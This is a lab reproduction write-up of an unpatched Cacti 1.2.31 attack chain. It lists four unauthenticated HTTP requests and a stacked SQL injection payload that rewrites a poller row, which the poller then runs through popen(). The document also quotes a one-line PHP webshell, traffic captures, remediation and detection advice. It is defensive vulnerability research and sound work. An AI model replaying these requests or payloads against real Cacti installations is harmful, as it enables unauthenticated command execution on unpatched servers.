# Cacti 1.2.31 — "4HTTP2ROOT": anonymous guest to command execution in four requests

Lab: `cacti-1.2.31/` (this directory). Image: `topsec/cacti:1.2.31`, from the
upstream 1.2.31 release source on `debian:bookworm` with Apache, PHP 8.2 and
MariaDB. Debian bookworm, x86_64 host, Docker.

**No CVE has been assigned, and Cacti has not released 1.2.32.** So this lab has no
fixed build to diff against, and it does not pretend otherwise — see section 8 for
what the `clean` mode is and, more importantly, what it is not.

Published by ek0ms savi0r (Church of Malware) on 2026-11-26 as 4HTTP2ROOT /
4HTTP2SHELL. The finding is the author's; the chain was re-verified here against the
1.2.31 source and a running instance, and the deviations from the original are
recorded rather than smoothed over.

---

## 1. Summary

Four unauthenticated HTTP requests take a stock Cacti 1.2.31 from "no credentials"
to command execution as the web-server user. Four separate trust gaps line up, and
each one is necessary:

1. the **guest** account can write arbitrary strings into a setting that is treated
   as a number;
2. a database-stored **default value** bypasses the request-side integer filter,
   because the default path never calls `FILTER_VALIDATE_INT`;
3. that value is concatenated into a `LIMIT` clause, and PDO runs **stacked**
   statements, so an `UPDATE` inside it executes even though the response is a normal
   preview page;
4. the realtime **poller** hands `poller_item.arg1` — the row that step 2 just
   rewrote — to `popen()`.

The two ends of that list are what make it a vulnerability rather than a curiosity:
the row a guest can write is the row the poller executes.

CWE-89 (SQL injection) leading to CWE-78 (OS command injection). No CVSS vector is
asserted — none was published and none was computed here.

## 2. Affected product and version

| | |
|---|---|
| Product | Cacti |
| Affected | 1.2.31 |
| Fixed | **none** — no 1.2.32 has been released |
| CVE | **none assigned** |
| Public name | 4HTTP2ROOT / 4HTTP2SHELL |
| Published | 2026-11-26, ek0ms savi0r |

## 3. The chain, per link

Each step has the instruction or line that makes it work, checked against the 1.2.31
source tree. The line numbers are 1.2.31's.

### Link 1 — guest reaches `auth_profile.php`

`auth_profile.php:24` sets `$guest_account = true`, so the page does not require a
login. An anonymous `GET` receives a guest session and a CSRF token, which is what
the next step needs.

This is the link the control switches off. Everything downstream depends on it, which
is exactly why turning it off is a meaningful negative test (section 8).

### Link 2 — an arbitrary string into a numeric setting

`auth_profile.php:185`, the `update_data` branch, checks only that the setting *name*
exists. It does not check that the value is of the setting's type:

```php
/* only checks the name, not the value's type */
```

Storage itself is a prepared statement and is safe. The defect is that this value is
later *consumed* as SQL syntax.

`settings_user.value` is `varchar(4096)` — enough room for the payload.

### Link 3 — the default value skips the filter

`lib/html_graph.php:87`:

```php
'graphs' => array(
    'filter'  => FILTER_VALIDATE_INT,
    'pageset' => true,
    'default' => read_user_setting('preview_graphs_per_page', 20)
),
```

`validate_store_request_vars()` runs the filter only when the request parameter is
**present**. When it is absent, it calls `set_request_var($variable, $options['default'])`
directly, and that path never applies `FILTER_VALIDATE_INT`. `clear=1` kills the
session variable first and so falls back to the stored default — which is the value
step 2 wrote. See `lib/html_utility.php:661`.

So the request-side filter is not bypassed by a clever encoding; it is never reached.

### Link 4 — into `LIMIT`, with stacked statements enabled

`graph_view.php:487` → `lib/auth.php:1475`:

```php
$limit = (get_request_var('graphs')*(get_request_var('page')-1)) . ',' . get_request_var('graphs');
...
if ($sql_limit != '') { $sql_limit = "LIMIT $sql_limit"; }
```

The value ends up as `LIMIT 0,1;UPDATE poller_item SET arg1=…;-- ` and PDO executes
the stacked `UPDATE`. The request still returns HTTP 200 with a rendered preview; the
only trace is a PHP warning in the log.

### Link 5 — the poller runs the row

`cmd_realtime.php:221` → `lib/poller.php:37`:

```php
$output = trim(exec_poll($item['arg1']));
...
$fp = popen($command, 'r');
```

`poller_item.arg1` is whatever step 2 wrote, and `popen()` puts it through a shell.

## 4. Attack path

1. `GET /cacti/auth_profile.php?tab=general&header=false` — guest session + CSRF token.
2. `POST /cacti/auth_profile.php?tab=general&action=update_data&header=false` with
   `preview_graphs_per_page = 1;UPDATE poller_item SET arg1=0x… WHERE local_data_id=1;--`.
3. `GET /cacti/graph_view.php?action=preview&page=1&clear=1` — the stacked SQL runs.
4. `GET /cacti/graph_realtime.php?action=init&local_graph_id=1&ds_step=10&size=90` —
   the poller executes `arg1`.
5. `GET /cacti/cache/4http2root-proof.txt` — the injected command's output.

No credentials anywhere, and no prior state: unlike a race-condition chain, the four
requests work on a freshly started container. That was measured — the container used
for the capture was created for that run.

## 5. Payload used

The command is written into the SQL as a hex literal so the payload contains no
quote that would need escaping:

```
preview_graphs_per_page = 1;UPDATE poller_item SET arg1=0x6964203e202f… WHERE local_data_id=1;--
```

which decodes to:

```
id > /var/www/html/cacti/cache/4http2root-proof.txt
```

The output goes to `cache/`, which `www-data` can write and Apache will serve, so the
verdict is read back over HTTP. That is the whole point: nothing has to be executed
inside the container to check the result.

## 6. Reproduction

```bash
docker run -itdP --name cacti-lab topsec/cacti:1.2.31
docker port cacti-lab 80/tcp

# vulnerable state (the default): the chain must complete
python3 poc/4http2root.py --expect exploit --target http://127.0.0.1:<port>/cacti

# negative control: guest user off, the chain must stop at step 1
docker exec -w /var/www/html/cacti cacti-lab php /usr/local/bin/lab-state.php clean
python3 poc/4http2root.py --expect clean --target http://127.0.0.1:<port>/cacti
```

Measured, one run each:

```
exploit
  1  GET auth_profile.php (anonymous)    guest session        guest session          OK
  2  POST update_data (stacked SQL)      HTTP 200, 0B         HTTP 200               OK
  3  GET graph_view preview&clear=1      HTTP 200, preview    HTTP 200, not denied   OK
  4  GET graph_realtime init (popen)     HTTP 200, graph=1    JSON with local_graph_id  OK
  5  GET the injected command's output   uid=33(www-data) …   uid= in body           OK
HEADLINE : CONFIRMED -- … read back over HTTP: uid=33(www-data) gid=33(www-data) …

clean
  1  GET auth_profile.php (anonymous)    login page           login page             OK
HEADLINE : CONFIRMED -- with the guest user disabled the chain stops at step 1 …
```

`--expect` selects which behaviour is required, and the script exits non-zero when
the instance disagrees. Pointing `--expect clean` at an exploitable instance fails
with `MISMATCH` and exit 1 — a guard against a script that passes by guessing.

The chain was run three times end to end during this work; all three passed.

## 7. Evidence

`captures/4http2root.pcap` — one full run, host `dumpcap`, 68 packets.

```
tshark -r captures/4http2root.pcap -Y http.request \
       -T fields -e frame.number -e http.request.method -e http.request.uri
4    GET  /cacti/auth_profile.php?tab=general&header=false
18   POST /cacti/auth_profile.php?tab=general&action=update_data&header=false
28   GET  /cacti/graph_view.php?action=preview&page=1&clear=1
46   GET  /cacti/graph_realtime.php?action=init&local_graph_id=1&ds_step=10&size=90
62   GET  /cacti/cache/4http2root-proof.txt
```

The POST body carries the stacked SQL in clear text:

```
tshark -r captures/4http2root.pcap -Y 'http.request.method=="POST"' \
       -T fields -e urlencoded-form.value
…,preview_graphs_per_page,1;UPDATE poller_item SET arg1=0x6964203e202f… WHERE local_data_id=1;--
```

and frame 64 is the readback, which is the actual proof:

```
tshark -r captures/4http2root.pcap -Y 'frame.number==64' -T fields -e http.response.code -e http.file_data
200   7569643d3333287777772d6461746129…   ->  "uid=33(www-data) gid=33(www-data) …"
```

So the capture contains the injection **and** the command's output. A report whose
payload does not appear in its own capture is broken; this one can be checked from
the file.

`captures/4http2root.txt` is the raw transcript of one run.

## 8. Fidelity and gaps

Genuine vendor code: the whole Cacti 1.2.31 release source tree, unmodified, from the
upstream `release/1.2.31` tag. The image does not patch Cacti; what it adds is the
surrounding Apache/MariaDB plumbing and a lab-state switcher.

### What `--expect clean` is, and what it is not

It is a **negative control**, not a differential against a fix.

Cacti has not released 1.2.32 and this issue has no CVE, so there is no fixed build
to run. `clean` does the next best thing: it sets `settings.guest_user = 0`, the
mitigation in section 9, and shows that the same four requests then stop at step 1.
That proves **guest identity is a necessary condition of the chain**. It does *not*
prove that any patch works, because no patch exists.

This is a weaker evidence grade than the `zoneminder-1.38` lab in this repository,
which runs a real fixed build. The difference is stated here rather than left for a
reader to notice.

### "ROOT" is conditional, and the name overstates it

The public name is 4HTTP2ROOT. The original author's lab ran the web tier as `root`,
so their screenshot shows `uid=0`. In an ordinary deployment the web tier runs as an
unprivileged user — here `www-data` — and so the command runs as `www-data`.

**Escalating from `www-data` to root needs a different vulnerability and is not part
of this chain.** This image therefore demonstrates 4HTTP2**SHELL**, not
4HTTP2**ROOT**, and calling it "direct root" would be false.

### Not covered

- **Lateral movement.** Reading SNMP community strings, device credentials or
  `include/config.php` is something any shell can do afterwards; it is not a property
  of this chain and was not demonstrated.
- **Persistence.** The PoC writes a static output file. The author's original wrote a
  live `<?php system($_GET['c']);?>` webshell; that step was deliberately not taken,
  because command execution is already proven and a webshell only adds risk to
  whoever runs the lab.
- **Non-default deployments.** `realtime_enabled` is on by default in this image; a
  site with realtime disabled would not have link 5.
- **Other paths into the same two sinks.** Other settings writing to
  `poller_item.arg1`, and other consumers of `LIMIT`, were not enumerated.
- **Whether the log warning alerts anyone.** This is the interesting operational
  question and it cannot be answered in a lab. A real attack leaves a non-numeric
  `PHP ERROR WARNING` in `log/cacti.log`; the request still succeeds, and the author's
  point is that most teams never look at that warning.

## 9. Remediation

No vendor patch exists. In order of directness:

1. **Disable the guest user** (`Configuration → Settings → Authentication → Guest
   User = No User`). This is what `LAB_MODE=clean` does, and it is what stops link 1.
2. Put Cacti behind a VPN or a filtered management network.
3. Verify the web tier and the poller do **not** run as root. This does not prevent
   the chain; it bounds what a successful chain is worth.
4. Hunt for the artefacts: a non-numeric `settings_user.value` for
   `preview_graphs_per_page`, and unexpected commands in `poller_item.arg1`.
5. Watch for a non-numeric warning from `graph_view.php` in `log/cacti.log`.
6. Track whether Cacti ships a fixed release.

## 10. What was verified against 1.2.31 source

Not transcribed from the PoC — each link was read in the 1.2.31 tree:

| Link | Location | Confirmed |
|---|---|---|
| guest may reach the page | `auth_profile.php:24` `$guest_account = true` | ✓ |
| arbitrary string write | `auth_profile.php:185` checks name, not type | ✓ |
| default bypasses the filter | `lib/html_utility.php:661` default path skips the filter | ✓ |
| value concatenated into `LIMIT` | `graph_view.php:487` → `lib/auth.php:1475` | ✓ |
| `popen` sink | `cmd_realtime.php:221` → `lib/poller.php:37` | ✓ |

Also confirmed: `settings_user.value` is `varchar(4096)`; `poller_item.arg1` is
`TEXT`; PDO multi-statement is not disabled; `realtime_enabled` defaults to on.

## 11. References

- [4HTTP2SHELL PoC and the author's notes](https://github.com/ekomsSavior/Sad-Girls-0day-Club/tree/main/4http2shell)
- [Cacti 1.2.31 source](https://github.com/Cacti/cacti/tree/release/1.2.31)
- [Vulnerability News coverage](https://securityonline.info/cacti-zero-day-rce-4http2root-poc/)
